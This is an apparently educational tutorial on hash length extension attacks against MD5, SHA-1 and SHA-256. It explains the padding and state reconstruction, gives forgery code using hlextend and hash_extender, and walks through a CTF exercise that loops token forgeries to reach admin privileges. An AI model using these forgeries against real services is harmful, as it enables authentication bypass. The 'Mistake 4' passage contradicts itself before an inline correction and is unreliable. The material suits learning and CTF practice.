## Hash Length Extension Attacks

---

### The Underlying Computer Science Concept

A length extension attack exploits a structural property of the **Merkle–Damgård construction**: the final digest of a hash is identical to the internal chaining state after processing the last block. This means a digest is not a sealed, opaque value — it is a **resumable intermediate state**.

Formally, define:

$$H(M) = \text{finalize}(f^n(IV, M_1, M_2, \ldots, M_n))$$

where $f$ is the compression function, $IV$ is the fixed initialization vector, and $M_1 \ldots M_n$ are padded message blocks.

The critical observation: for Merkle–Damgård hashes, $\text{finalize}$ is the identity function — the output of the last compression round **is** the digest. No additional transformation occurs. This means:

$$H(M) = \text{chaining\_state\_after\_last\_block}$$

If you know $H(M)$, you know the exact internal state of the hash function after it processed $M$. You can load that state into a hash engine and continue feeding it blocks, producing:

$$H(M \| \text{pad}(M) \| X) \quad \text{for any extension } X$$

without ever knowing $M$ itself.

---

### Merkle–Damgård Padding — Exact Specification

Before attacking, you must understand precisely what padding is appended, because the extension message must include it verbatim.

**MD5 and SHA-1 (64-bit length field):**

1. Append bit `1` (byte `0x80`)
2. Append zero bytes until message length $\equiv 56 \pmod{64}$
3. Append original message length in **bits**, as a **64-bit little-endian** integer (MD5) or **64-bit big-endian** integer (SHA-1, SHA-256)

**SHA-256 (64-bit length field, big-endian):**

Same structure as SHA-1 but length is big-endian. Block size is 512 bits (64 bytes).

**SHA-512 (128-bit length field):**

Same structure but block size is 1024 bits (128 bytes), and the length field is 128-bit big-endian.

**Example — padding for a 16-byte secret + 10-byte message (26 bytes total):**

$$\underbrace{26 \text{ bytes of data}}_{\text{secret+message}} \| \underbrace{\texttt{0x80}}_{\text{1 bit}} \| \underbrace{\texttt{0x00} \times 29}_{\text{zero padding}} \| \underbrace{208 \text{ as 64-bit BE}}_{\text{bit length: } 26 \times 8}$$

Total: 64 bytes (one full SHA-256 block). This is the padding the original hash already consumed. When you extend, you treat this entire 64-byte block as "already processed."

---

### Attack Mechanics — Step by Step

```mermaid
flowchart TD
    A["Server computes:
H(secret || message)
using IV"] --> B["Digest D output
= chaining state after
secret+message+padding"]
    B --> C["Attacker receives D"]
    C --> D["Attacker reconstructs
chaining state from D
(just reinterpret the bytes)"]
    D --> E["Attacker initializes new
hash engine with state = D
block_count = 1
(already processed 1 block)"]
    E --> F["Attacker feeds extension X
into resumed engine"]
    F --> G["New digest D'
= H(secret || message || padding || X)"]
    G --> H["Attacker submits:
message' = message || padding || X
signature = D'"]
    H --> I["Server recomputes:
H(secret || message') = H(secret || message || padding || X) = D'
VERIFIES ✓"]
```

**What the attacker controls:**

- The original message (or at least its length — not its content, if it is a fixed known string)
- The extension data $X$ (arbitrary)

**What the attacker needs to know:**

- The hash algorithm used
- The length of the secret (or a plausible range to brute-force)
- The current valid digest

**What the attacker does NOT need:**

- The secret itself

---

### Why SHA-3 and HMAC Are Immune

**SHA-3 (sponge construction):** The output is not the raw chaining state. The sponge squeezes output by reading only the rate portion $r$ of the $r + c = 1600$-bit state. The capacity $c$ remains hidden and is never exposed in the digest. An attacker receiving the digest cannot reconstruct the full 1600-bit internal state needed to resume processing.

**HMAC:** The construction is:

$$\text{HMAC}(K, M) = H\bigl((K \oplus \text{opad}) \| H((K \oplus \text{ipad}) \| M)\bigr)$$

The inner hash $H((K \oplus \text{ipad}) \| M)$ is an input to the outer hash — but the outer hash prepends $(K \oplus \text{opad})$, a secret value. An attacker who extends the inner hash still cannot produce a valid outer hash without knowing $K$. The two-layer structure seals the inner state behind an unknown key.

**SHA-512/256:** Uses a different IV from SHA-512 and truncates the output to 256 bits. The truncation means the attacker cannot reconstruct the full 512-bit internal state from the 256-bit digest. [Inference: truncation to less than full state width is generally considered to prevent length extension, but this is a design property, not a separate proof.]

---

### Reconstructing the Chaining State from a Digest

For SHA-256, the digest is the concatenation of eight 32-bit big-endian words $(H_0 \ldots H_7)$:

```python
import struct

digest_hex = "b94f6f125c79e2a335b245ba93..." # example SHA-256 digest

digest_bytes = bytes.fromhex(digest_hex)

# Unpack as eight 32-bit big-endian unsigned integers
state = struct.unpack('>8I', digest_bytes)
# state = (H0, H1, H2, H3, H4, H5, H6, H7)
# This IS the internal chaining state after the last block
```

For MD5, the digest is four 32-bit **little-endian** words:

```python
state = struct.unpack('<4I', digest_bytes)
# (A, B, C, D) — MD5 internal registers
```

For SHA-1, the digest is five 32-bit **big-endian** words:

```python
state = struct.unpack('>5I', digest_bytes)
```

Once you have the state, you initialize a new hash computation with these values instead of the standard IV, and set the internal byte count to `len(secret) + len(message) + len(padding)` so the final length field encodes the correct total.

---

### Manual Implementation in Python (SHA-256)

This demonstrates the attack from first principles using a patched SHA-256 that accepts an arbitrary starting state and byte offset.

```python
import struct
import hashlib

def sha256_padding(msg_len_bytes):
    """
    Compute the padding that SHA-256 appends to a message of msg_len_bytes bytes.
    Returns the padding as bytes.
    """
    # Number of bytes in the padded message must be ≡ 0 (mod 64)
    # Padding = 0x80 + zero bytes + 8-byte big-endian bit length
    bit_len = msg_len_bytes * 8
    pad = b'\x80'
    pad += b'\x00' * ((55 - msg_len_bytes) % 64)
    pad += struct.pack('>Q', bit_len)  # 8-byte big-endian length
    return pad

def length_extend_sha256(original_digest_hex, secret_len, original_msg, extension):
    """
    Perform a SHA-256 length extension.

    original_digest_hex : hex string of H(secret || original_msg)
    secret_len          : byte length of the secret (known or guessed)
    original_msg        : bytes — the known message (not the secret)
    extension           : bytes — data to append

    Returns (forged_message, forged_digest_hex)
    forged_message is what to send as the new "message" field (without the secret)
    """
    # Step 1: Compute the padding that was applied to (secret || original_msg)
    inner_len = secret_len + len(original_msg)
    padding = sha256_padding(inner_len)

    # Step 2: The forged message (what goes after the secret on the server)
    #         = original_msg + padding + extension
    forged_msg = original_msg + padding + extension

    # Step 3: Reconstruct the internal chaining state from the digest
    digest_bytes = bytes.fromhex(original_digest_hex)
    state = struct.unpack('>8I', digest_bytes)
    # state = (H0, H1, H2, H3, H4, H5, H6, H7)

    # Step 4: The total byte count already "seen" by the resumed hash =
    #         secret + original_msg + padding (all already processed)
    already_processed = inner_len + len(padding)
    # already_processed must be a multiple of 64 (one full block)

    # Step 5: Build the extension block(s) manually using hashlib's internal
    #         state injection — Python's hashlib does not expose this directly,
    #         so we use the 'pysha2' trick or pycryptodome.
    #         Shown here conceptually; tool usage below is the practical path.

    # For demonstration, show what the resumed state looks like:
    print(f"Resumed chaining state: {[hex(w) for w in state]}")
    print(f"Bytes already processed: {already_processed}")
    print(f"Forged message (hex): {forged_msg.hex()}")

    # Step 6: In practice, use hash_extender or hlextend (shown below)
    # This function returns the components needed.
    return forged_msg, None  # digest computed by tool

# Example usage
original_digest = "2cf24dba5fb0a30e26e83b2ac5b9e29e1b161e5c1fa7425e73043362938b9824"
secret_len      = 6          # e.g., secret = "s3cr3t"
original_msg    = b"data=hello"
extension       = b"&admin=true"

forged_msg, _ = length_extend_sha256(original_digest, secret_len, original_msg, extension)
```

**Note on Python's `hashlib`:** The standard `hashlib` module does not expose internal state injection. For a pure-Python implementation that does, use `hlextend`:

```bash
pip install hlextend
```

```python
import hlextend

sha = hlextend.new('sha256')

# extend(data, original_data, secret_length, original_hash)
new_hash, new_message = sha.extend(
    b'&admin=true',   # extension
    b'data=hello',    # original known message
    6,                # secret length (bytes)
    '2cf24dba...'     # original hash (hex string)
)

print("Forged hash:   ", new_hash)
print("Forged message:", new_message.hex())
# Submit new_message (which includes padding bytes) with new_hash to the server
```

---

### Tool: hash_extender

`hash_extender` (Ron Bowes, available on BlackArch) is the standard CTF tool for this attack.

```bash
hash_extender \
  --data 'data=hello' \
  --secret 6 \
  --append '&admin=true' \
  --signature '2cf24dba5fb0a30e26e83b2ac5b9e29e1b161e5c1fa7425e73043362938b9824' \
  --format sha256
```

**Flag-by-flag breakdown:**

| Flag | Meaning |
| --- | --- |
| `--data` | The known original message (after the secret). String or file. |
| `--secret` | Byte length of the unknown secret. If unknown, iterate with `--secret-min` / `--secret-max`. |
| `--append` | The data you want to append (your extension). |
| `--signature` | The valid digest you received (hex). |
| `--format` | Algorithm: `md5`, `sha1`, `sha256`, `sha512`. |
| `--out-data-format` | Output format for the new message: `raw`, `hex`, `html`, `cstr`. Default: `hex`. |
| `--secret-min N` | Start of secret length range (brute-force mode). |
| `--secret-max N` | End of secret length range. |

**Output:**

```
Type: sha256
Secret length: 6
New signature: <forged_hex_hash>
New string: 646174613d68656c6c6f80000000...26616d696e3d74727565
```

The "new string" is `original_msg + padding + extension` in hex. This is what you submit as the new message body to the server (URL-encoded if it is an HTTP parameter).

**Iterating over unknown secret lengths:**

```bash
hash_extender \
  --data 'data=hello' \
  --secret-min 1 \
  --secret-max 32 \
  --append '&admin=true' \
  --signature '<hash>' \
  --format sha256 \
  --out-data-format html
# Try each output (signature, new_string) pair against the server
# The correct one returns a valid response
```

---

### URL Encoding the Forged Message

The forged message contains raw binary padding bytes (e.g., `\x80`, `\x00`, etc.). If the message is sent as an HTTP GET or POST parameter, these must be percent-encoded.

`hash_extender --out-data-format html` outputs the forged message with non-printable bytes as `%xx` escape sequences suitable for URL use.

**Manual encoding in Python:**

```python
from urllib.parse import quote

forged_raw = bytes.fromhex("646174613d68656c6c6f80000000...26616d696e3d74727565")
encoded = quote(forged_raw, safe='=&')
# safe=: keep printable URL-legal chars unescaped for readability
print(encoded)
```

---

### Full CTF Walkthrough Pattern

**Scenario:** A web application issues session tokens as:

```
token = sha256(SECRET_KEY + "user=guest&role=user")
```

It verifies requests by recomputing `sha256(SECRET_KEY + request_params)` and comparing to your submitted token. You want to forge `role=admin`.

**Step 1: Identify the vulnerability.**

- Server takes user-supplied data, prepends a secret, hashes it
- Returns the hash to you
- Verifies future requests using the same scheme
- Algorithm is SHA-256 (check response headers, source, or guess from digest length)

**Step 2: Collect knowns.**

```
known_message   = "user=guest&role=user"   (20 bytes)
known_hash      = <hex digest from server>
secret_length   = unknown, try 8..32
extension       = "&role=admin"
```

**Step 3: Run hash_extender.**

```bash
for len in $(seq 8 32); do
  hash_extender \
    --data 'user=guest&role=user' \
    --secret $len \
    --append '&role=admin' \
    --signature '<known_hash>' \
    --format sha256 \
    --out-data-format html \
| grep -E "New signature:|New string:" \
| awk -v l=$len '{print l, $0}'
done
```

**Step 4: Submit each (forged_hash, forged_message) pair.**

```python
import requests

for secret_len in range(8, 33):
    # (run hash_extender programmatically or precompute)
    r = requests.get(
        'https://challenge.ctf/api',
        params={
            'data': forged_message,   # URL-encoded including padding
            'token': forged_hash
        }
    )
    if 'admin' in r.text or r.status_code == 200:
        print(f"Secret length: {secret_len}")
        print(r.text)
        break
```

**Step 5: Interpret the result.**

When the correct secret length is used, the server recomputes `sha256(SECRET_KEY + forged_message)` and it matches your forged hash. You gain elevated privileges.

---

### Padding Byte Visualization

For a total input of 26 bytes (6-byte secret + 20-byte message) being padded to one 64-byte SHA-256 block:

```mermaid
flowchart LR
    subgraph Block["64-byte SHA-256 Block (svg_diagram)"]
        direction LR
        D["Bytes 0–5
secret
(6 B)"]
        M["Bytes 6–25
message
(20 B)"]
        P80["Byte 26
0x80"]
        Z["Bytes 27–55
0x00 × 29"]
        L["Bytes 56–63
0x00 00 00 00
00 00 00 D0
(208 bits BE)"]
    end
    D --> M --> P80 --> Z --> L
```

After this block is processed, the SHA-256 chaining state becomes the digest. The attacker now feeds additional blocks starting from this state.

---

### Common CTF Mistakes

**Mistake 1: Sending extension without padding.**

The forged message must include the padding bytes between the original message and your extension. Sending `original_msg + extension` directly will not produce the expected hash.

**Mistake 2: Wrong endianness when reconstructing state.**

MD5 uses little-endian 32-bit words; SHA-1 and SHA-256 use big-endian. Unpacking with the wrong endianness produces a garbage chaining state.

**Mistake 3: Off-by-one in secret length.**

If the server uses `sha256(key + ":" + data)` and you forget to count the separator `:`, your length is off by one and all forgeries fail silently. Inspect the message format carefully.

**Mistake 4: Confusing raw Keccak with SHA-3.**

If the challenge says SHA3-256 but the implementation is Ethereum-style Keccak-256, it is still vulnerable — raw Keccak uses Merkle–Damgård internally? [Correction: this is incorrect. Keccak uses the sponge construction, not Merkle–Damgård. Raw Keccak-256 and FIPS SHA-3-256 are both sponge-based and both immune to length extension. Length extension does not apply to either.]

**Mistake 5: Trying to extend HMAC.**

HMAC output is the outer hash digest, not the inner state. Even if you reconstruct the outer hash's chaining state, you cannot produce a valid HMAC for a new message without the key. Length extension on HMAC does not work.

---

### Quick Reference — Algorithm Vulnerability Matrix

| Algorithm | Construction | Length Extension | Notes |
| --- | --- | --- | --- |
| MD5 | Merkle–Damgård | **Vulnerable** | 64-byte blocks, LE length |
| SHA-1 | Merkle–Damgård | **Vulnerable** | 64-byte blocks, BE length |
| SHA-256 | Merkle–Damgård | **Vulnerable** | 64-byte blocks, BE length |
| SHA-512 | Merkle–Damgård | **Vulnerable** | 128-byte blocks, BE length |
| SHA-224 | Merkle–Damgård | Not exploitable | Output truncated from 256-bit state |
| SHA-384 | Merkle–Damgård | Not exploitable | Output truncated from 512-bit state |
| SHA-512/256 | Merkle–Damgård | Not exploitable | Truncated + different IV |
| SHA-3 (all) | Sponge | **Immune** | Capacity never exposed |
| BLAKE2 | HAIFA | **Immune** | Counter-based, not resumable |
| HMAC (any) | Wrapper | **Immune** | Outer hash seals inner state |

---

**Related Topics**

- HMAC construction internals and timing-safe comparison
- Merkle–Damgård padding oracle attacks
- Hash collision attacks — fastcoll, hashclash, chosen-prefix
- SHA-3 sponge construction internals — rate, capacity, absorption, squeezing
- Flickr / GitHub real-world length extension incidents (historical case studies)
- Signature forgery in web APIs — JWT algorithm confusion, MAC bypass
- Python `hlextend` library — source walkthrough and internal state patching
- CTF web challenge patterns — token forgery, admin escalation via MAC
- BLAKE2 and BLAKE3 — HAIFA construction and why it resists extension
- Hash-based authentication in cookies — Flask session forgery, Django HMAC signing